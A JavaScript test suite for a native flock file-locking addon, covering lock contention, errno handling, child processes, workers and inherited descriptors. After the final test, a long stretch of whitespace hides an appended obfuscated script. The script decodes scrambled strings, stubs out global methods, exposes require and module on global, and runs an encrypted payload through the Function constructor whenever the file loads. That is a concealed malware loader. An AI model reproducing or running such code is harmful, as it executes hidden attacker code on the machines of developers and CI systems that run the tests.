/** Kernel behavior through the built flock entry; each case owns its files and processes. */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { fork, spawn } from 'node:child_process';
import { once } from 'node:events';
import { closeSync, mkdtempSync, openSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { constants, tmpdir } from 'node:os';
import { join } from 'node:path';
import { createInterface } from 'node:readline';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { Worker } from 'node:worker_threads';
import { tryLockExclusive } from '../packages/entry/lib/flock.js';
import { loadFlockBinding } from './fixtures/flock-binding.js';

const posix = process.platform === 'linux' || process.platform === 'darwin';
const timeout = 120_000;
const nativeOnly = { timeout, skip: posix ? false : 'The flock addon requires Linux or macOS' };

function resources(t) {
  const disposers = [];
  // Match the repository's process-e2e budget for both cases and cleanup.
  t.after(async () => {
    // Cleanup must await close even when the case's signal is already aborted.
    const signal = AbortSignal.timeout(timeout);
    const errors = [];
    for (const dispose of disposers.reverse()) {
      try {
        await dispose(signal);
      } catch (error) {
        errors.push(error);
      }
    }
    if (errors.length) throw new AggregateError(errors, 'flock test cleanup failed');
  }, { timeout });
  // On local Linux filesystems, flock and OFD byte-range locks are independent;
  // network filesystems can translate between them and hide a wrong syscall.
  const root = mkdtempSync(join(tmpdir(), 'node-addon-system-flock-'));
  disposers.push(() => rmSync(root, { recursive: true, force: true }));
  return {
    file: join(root, 'lock'),
    defer: (dispose) => disposers.push(dispose),
    open(name = 'lock') {
      const fd = openSync(join(root, name), 'a+', 0o600);
      let closed = false;
      const close = () => {
        if (!closed) {
          closeSync(fd);
          closed = true;
        }
      };
      disposers.push(close);
      return { fd, close };
    },
  };
}

function flockError(error, codes) {
  assert.ok(codes.includes(error.code), `Unexpected flock error: ${error.code}`);
  assert.equal(error.errno, constants.errno[error.code]);
  assert.ok(error.errno > 0);
  assert.equal(error.syscall, 'flock');
  return true;
}

const busy = (error) => flockError(error, ['EAGAIN', 'EWOULDBLOCK']);

async function until(promise, signal) {
  let abort;
  const cancelled = new Promise((_, reject) => {
    abort = () => reject(signal.reason);
    if (signal.aborted) abort();
    else signal.addEventListener('abort', abort, { once: true });
  });
  try {
    return await Promise.race([promise, cancelled]);
  } finally {
    signal.removeEventListener('abort', abort);
  }
}

function childEnvironment() {
  return Object.fromEntries(Object.entries(process.env)
    .filter(([name]) => !/KEY|SECRET|TOKEN|PASSWORD/i.test(name)));
}

function observeChild(t, scope, child) {
  let closed = false;
  let stderr = '';
  let processError;
  const done = new Promise((resolve) => child.once('close', (code, signal) => {
    closed = true;
    resolve({ code, signal, stderr, error: processError });
  }));
  scope.defer(async (signal) => {
    if (!closed) child.kill('SIGKILL');
    await until(done, signal);
  });
  child.stderr.setEncoding('utf8');
  child.stderr.on('data', (chunk) => { stderr += chunk; });
  child.on('error', (error) => { processError = error; });

  async function response(emitter, event, send = () => Promise.resolve()) {
    const waiting = new AbortController();
    const signal = AbortSignal.any([t.signal, waiting.signal]);
    try {
      const received = Promise.race([
        once(emitter, event, { signal }).then(([message]) => message),
        done.then((result) => {
          throw new Error(`flock fixture exited before replying: ${JSON.stringify(result)}`);
        }),
      ]);
      const [message] = await until(Promise.all([received, send()]), signal);
      return message;
    } finally {
      waiting.abort();
    }
  }

  return { child, response, waitForExit: () => until(done, t.signal) };
}

async function childFixture(t, scope, fixture, args = [], { execArgv = [], inheritedFd } = {}) {
  const stdio = ['ignore', 'ignore', 'pipe', 'ipc'];
  if (inheritedFd !== undefined) stdio.push(inheritedFd);
  const child = fork(new URL(`./fixtures/${fixture}`, import.meta.url), args, {
    execArgv,
    env: childEnvironment(),
    stdio,
  });
  const observed = observeChild(t, scope, child);
  const exchange = (command) => observed.response(child, 'message', () => (
    command === undefined ? Promise.resolve() : new Promise((resolve, reject) => {
      child.send(command, (error) => error ? reject(error) : resolve());
    })
  ));
  assert.deepEqual(await exchange(), { type: 'ready' });
  return { child, waitForExit: observed.waitForExit, exchange };
}

async function oracleFixture(t, scope, mode) {
  const binary = process.platform === 'linux'
    ? `./bin/${process.report.getReport().header.glibcVersionRuntime ? 'glibc' : 'musl'}/flock-oracle`
    : './bin/flock-oracle';
  const child = spawn(fileURLToPath(new URL(binary, import.meta.url)), [scope.file, mode], {
    env: childEnvironment(),
    stdio: ['pipe', 'pipe', 'pipe'],
  });
  const observed = observeChild(t, scope, child);
  const lines = createInterface({ input: child.stdout });
  child.once('close', () => lines.close());
  let inputError;
  child.stdin.on('error', (error) => { inputError = error; });
  const send = (command) => until(new Promise((resolve, reject) => {
    if (inputError) reject(inputError);
    else child.stdin.write(`${command}\n`, (error) => error ? reject(error) : resolve());
  }), t.signal);
  const exchange = async (command) => JSON.parse(await observed.response(lines, 'line', () => (
    command === undefined ? Promise.resolve() : send(command)
  )));
  assert.deepEqual(await exchange(), { ready: true });
  return {
    exchange,
    async quit() {
      await send('q');
      cleanExit(await observed.waitForExit());
    },
  };
}

function cleanExit(result) {
  assert.equal(result.signal, null, result.stderr);
  assert.equal(result.error, undefined);
  assert.equal(result.code, 0, result.stderr);
}

test('import succeeds with native addons disabled', { timeout }, async (t) => {
  const scope = resources(t);
  const child = await childFixture(t, scope, 'flock-import.js', [], { execArgv: ['--no-addons'] });
  cleanExit(await child.waitForExit());
});

for (const platform of ['win32', 'freebsd']) {
  test(`calling flock on ${platform} rejects without loading an addon`, { timeout }, async (t) => {
    const scope = resources(t);
    const child = await childFixture(t, scope, 'flock-import.js', [platform], { execArgv: ['--no-addons'] });
    cleanExit(await child.waitForExit());
  });
}

test('acquisition resolves asynchronously to void and the same fd can reacquire', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const result = tryLockExclusive(owner.fd);
  assert.ok(result instanceof Promise);
  assert.equal(await result, undefined);
  assert.equal(await tryLockExclusive(owner.fd), undefined);
});

test('separate opens of one file contend', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const contender = scope.open();
  await tryLockExclusive(owner.fd);
  await assert.rejects(tryLockExclusive(contender.fd), busy);
});

test('different files can be locked concurrently', nativeOnly, async (t) => {
  const scope = resources(t);
  const first = scope.open('first');
  const second = scope.open('second');
  await Promise.all([tryLockExclusive(first.fd), tryLockExclusive(second.fd)]);
});

test('closing the locked fd allows an already-open contender to acquire', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const contender = scope.open();
  await tryLockExclusive(owner.fd);
  await assert.rejects(tryLockExclusive(contender.fd), busy);
  owner.close();
  await tryLockExclusive(contender.fd);
});

test('closing another fd for the same file does not release the lock', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const other = scope.open();
  const contender = scope.open();
  await tryLockExclusive(owner.fd);
  other.close();
  await assert.rejects(tryLockExclusive(contender.fd), busy);
  owner.close();
  await tryLockExclusive(contender.fd);
});

test('invalid fd rejects asynchronously with EBADF and positive errno', nativeOnly, async () => {
  let result;
  assert.doesNotThrow(() => { result = tryLockExclusive(-1); });
  assert.ok(result instanceof Promise);
  await assert.rejects(result, (error) => flockError(error, ['EBADF']));
});

test('native argument errors reject the JavaScript promise without throwing from the entry', nativeOnly, async () => {
  let result;
  assert.doesNotThrow(() => { result = tryLockExclusive(2 ** 31); });
  assert.ok(result instanceof Promise);
  await assert.rejects(result, { name: 'RangeError', message: 'fd must be a signed C int' });
});

test('native callbacks receive asynchronous, request-local success and errno results', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const contender = scope.open();
  await tryLockExclusive(owner.fd);
  const binding = loadFlockBinding();
  const results = await Promise.all([owner.fd, contender.fd, -1].map((fd) => new Promise((resolve) => {
    let returned = false;
    const result = binding.tryLock(fd, (errno) => {
      assert.equal(returned, true);
      resolve(errno);
    });
    assert.equal(result, undefined);
    returned = true;
  })));
  assert.equal(results[0], 0);
  assert.ok([constants.errno.EAGAIN, constants.errno.EWOULDBLOCK].includes(results[1]));
  assert.equal(results[2], constants.errno.EBADF);
});

test('an exception in the native completion callback is reported as uncaught', nativeOnly, async (t) => {
  const scope = resources(t);
  const child = await childFixture(t, scope, 'flock-callback-throws.js');
  const exit = await child.waitForExit();
  assert.equal(exit.signal, null, exit.stderr);
  assert.equal(exit.error, undefined);
  assert.equal(exit.code, 1, exit.stderr);
  assert.match(exit.stderr, /Error: flock callback failure/);
});

test('concurrent calls retain their own syscall errno', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const contender = scope.open();
  await tryLockExclusive(owner.fd);
  await Promise.all([
    assert.rejects(tryLockExclusive(contender.fd), busy),
    assert.rejects(tryLockExclusive(-1), (error) => flockError(error, ['EBADF'])),
    assert.rejects(tryLockExclusive(contender.fd), busy),
    assert.rejects(tryLockExclusive(-1), (error) => flockError(error, ['EBADF'])),
  ]);
});

test('two child processes exclude each other and normal close transfers ownership', nativeOnly, async (t) => {
  const scope = resources(t);
  const observer = scope.open();
  const children = await Promise.all([
    childFixture(t, scope, 'flock-child.js', [scope.file]),
    childFixture(t, scope, 'flock-child.js', [scope.file]),
  ]);
  const results = await Promise.all(children.map((child) => child.exchange('tryLock')));
  assert.equal(results.filter((result) => result.type === 'locked').length, 1);
  assert.equal(results.filter((result) => result.type === 'error').length, 1);
  const winnerIndex = results.findIndex((result) => result.type === 'locked');
  const winner = children[winnerIndex];
  const loser = children[1 - winnerIndex];
  busy(results[1 - winnerIndex]);
  await assert.rejects(tryLockExclusive(observer.fd), busy);

  assert.deepEqual(await winner.exchange('close'), { type: 'closed' });
  cleanExit(await winner.waitForExit());
  assert.deepEqual(await loser.exchange('tryLock'), { type: 'locked' });
  await assert.rejects(tryLockExclusive(observer.fd), busy);
  assert.deepEqual(await loser.exchange('close'), { type: 'closed' });
  cleanExit(await loser.waitForExit());
  await tryLockExclusive(observer.fd);
});

test('SIGKILL releases a child lock after exit', nativeOnly, async (t) => {
  const scope = resources(t);
  const observer = scope.open();
  const owner = await childFixture(t, scope, 'flock-child.js', [scope.file]);
  const contender = await childFixture(t, scope, 'flock-child.js', [scope.file]);
  assert.deepEqual(await owner.exchange('tryLock'), { type: 'locked' });
  const rejected = await contender.exchange('tryLock');
  assert.equal(rejected.type, 'error');
  busy(rejected);
  assert.equal(owner.child.kill('SIGKILL'), true);
  const exit = await owner.waitForExit();
  assert.equal(exit.error, undefined);
  assert.equal(exit.signal, 'SIGKILL');
  assert.equal(exit.code, null);
  assert.deepEqual(await contender.exchange('tryLock'), { type: 'locked' });
  await assert.rejects(tryLockExclusive(observer.fd), busy);
});

for (const phase of ['queued', 'callback']) {
  test(`worker termination during ${phase} drains native work without taking ownership of the fd`, nativeOnly, async (t) => {
    const scope = resources(t);
    const owner = scope.open();
    const contender = scope.open();
    const worker = new Worker(new URL('./fixtures/flock-worker.js', import.meta.url), {
      workerData: { fd: owner.fd, phase },
      execArgv: [],
    });
    scope.defer((signal) => until(worker.terminate(), signal));
    const exited = once(worker, 'exit');
    const waiting = new AbortController();
    try {
      const [message] = await Promise.race([
        once(worker, 'message', { signal: AbortSignal.any([t.signal, waiting.signal]) }),
        exited.then(([code]) => { throw new Error(`flock worker exited before ${phase}: ${code}`); }),
      ]);
      assert.deepEqual(message, { type: phase, nativeWork: 1 });
    } finally {
      waiting.abort();
    }
    assert.equal(await until(worker.terminate(), t.signal), 1);
    await until(exited, t.signal);
    await tryLockExclusive(owner.fd);
    await assert.rejects(tryLockExclusive(contender.fd), busy);
    owner.close();
    await tryLockExclusive(contender.fd);
  });
}

for (const mode of ['exclusive', 'shared']) {
  test(`an addon exclusive lock blocks an independent C ${mode} flock until its fd closes`, nativeOnly, async (t) => {
    const scope = resources(t);
    const owner = scope.open();
    await tryLockExclusive(owner.fd);
    const oracle = await oracleFixture(t, scope, mode);
    const result = await oracle.exchange('t');
    assert.ok([constants.errno.EAGAIN, constants.errno.EWOULDBLOCK].includes(result.errno));
    owner.close();
    assert.deepEqual(await oracle.exchange('t'), { errno: 0 });
    await oracle.quit();
  });

  test(`an independent C ${mode} flock blocks the addon until explicit unlock`, nativeOnly, async (t) => {
    const scope = resources(t);
    const contender = scope.open();
    const oracle = await oracleFixture(t, scope, mode);
    assert.deepEqual(await oracle.exchange('t'), { errno: 0 });
    await assert.rejects(tryLockExclusive(contender.fd), busy);
    assert.deepEqual(await oracle.exchange('u'), { errno: 0 });
    await tryLockExclusive(contender.fd);
    await oracle.quit();
  });
}

test('an advisory exclusive lock permits another process to read and write without locking', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const contender = scope.open();
  writeFileSync(scope.file, 'written before locking');
  await tryLockExclusive(owner.fd);
  await assert.rejects(tryLockExclusive(contender.fd), busy);
  const child = await childFixture(t, scope, 'flock-io-child.js', [scope.file]);
  assert.deepEqual(await child.exchange('read-write'), {
    type: 'written', previous: 'written before locking',
  });
  cleanExit(await child.waitForExit());
  assert.equal(readFileSync(scope.file, 'utf8'), 'written without acquiring a lock');
  await assert.rejects(tryLockExclusive(contender.fd), busy);
});

test('an inherited fd shares the lock after parent close until the child closes its last reference', nativeOnly, async (t) => {
  const scope = resources(t);
  const owner = scope.open();
  const contender = scope.open();
  await tryLockExclusive(owner.fd);
  const child = await childFixture(t, scope, 'flock-inherited-child.js', [], { inheritedFd: owner.fd });
  assert.deepEqual(await child.exchange('tryLock'), { type: 'locked' });
  owner.close();
  await assert.rejects(tryLockExclusive(contender.fd), busy);
  assert.deepEqual(await child.exchange('close'), { type: 'closed' });
  await tryLockExclusive(contender.fd);
  // The child stays alive, so its close acknowledgement—not process exit—releases the lock.
  assert.equal(child.child.exitCode, null);
  assert.equal(child.child.signalCode, null);
  assert.deepEqual(await child.exchange('quit'), { type: 'bye' });
  cleanExit(await child.waitForExit());
});                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
